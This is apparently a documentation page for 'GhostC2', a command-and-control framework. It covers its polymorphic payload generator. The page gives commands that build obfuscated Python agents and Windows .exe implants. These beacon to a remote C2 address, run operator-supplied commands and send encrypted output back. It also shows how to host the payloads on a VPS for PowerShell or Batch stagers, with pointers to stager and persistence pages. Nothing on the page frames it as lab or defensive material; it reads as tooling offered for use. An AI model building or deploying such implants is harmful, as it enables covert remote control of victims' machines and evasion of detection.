\# 🧬 Payload Generation

GhostC2 includes a polymorphic payload generator that outputs randomized `.py` files and optionally compiles them into `.exe` format for Windows targets.

The generator is located at:

```
tools/generate_payload.py
```

---

## 🔧 Features

- Randomized variable names for each payload
- AES-256 encrypted communication
- Automatically imports the crypto module using an absolute path
- Optional compilation to `.exe` via `--exe` flag
- Automatically outputs to `builds/` directory

---

## ⚙️ Requirements

Install PyInstaller if you plan to build `.exe` files:

```bash
pip install pyinstaller
```

---

## 🛠 How to Generate a Python Payload

```bash
python tools/generate_payload.py
```

This will create a file like:

```
builds/ghost_payload_20250514_133733.py
```

Each run generates a unique, obfuscated agent script that contacts the default C2 server on `localhost:8080`.

---

## 💾 How to Generate a Windows Executable

```bash
python tools/generate_payload.py --exe
```

This will generate both:

- A `.py` version of the payload
- A compiled `.exe` file using PyInstaller

The `.exe` will appear in:

```
builds/ghost_payload_20250514_133733.exe
```

---

## 🌐 Example with Custom C2 Address

To generate a payload that connects to a remote C2 server (e.g., `10.10.10.10`):

```bash
python tools/generate_payload.py \
  --c2 http://10.10.10.10:8080/beacon \
  --result http://10.10.10.10:8080/result
```

To also compile it to `.exe`:

```bash
python tools/generate_payload.py \
  --c2 http://10.10.10.10:8080/beacon \
  --result http://10.10.10.10:8080/result \
  --exe
```

---

## 🔒 What the Payload Does

Each payload:

1. Contacts the C2 server over HTTP
2. Encrypts all traffic with AES-256-CBC
3. Requests tasks from the server
4. Executes commands returned by the operator
5. Sends output back to the C2 in encrypted form

---

## 📁 Output Directory

All generated payloads are saved in:

```
builds/
```

You can serve this directory over HTTP or Nginx for use with stagers.

---

## 📦 Deployment Tip

Upload the compiled `.exe` payload to your server:

```bash
scp builds/ghost_payload_*.exe user@your.vps.ip:/var/www/html/builds/
```

It will be accessible via:

```
http://your.vps.ip/builds/ghost_payload.exe
```

Useful for pairing with PowerShell or Batch stagers.

---

## ⏭ Next:

- [Stagers](./Stagers)
- [Operator Console](./Operator-Usage)
- [Persistence Techniques](./Persistence)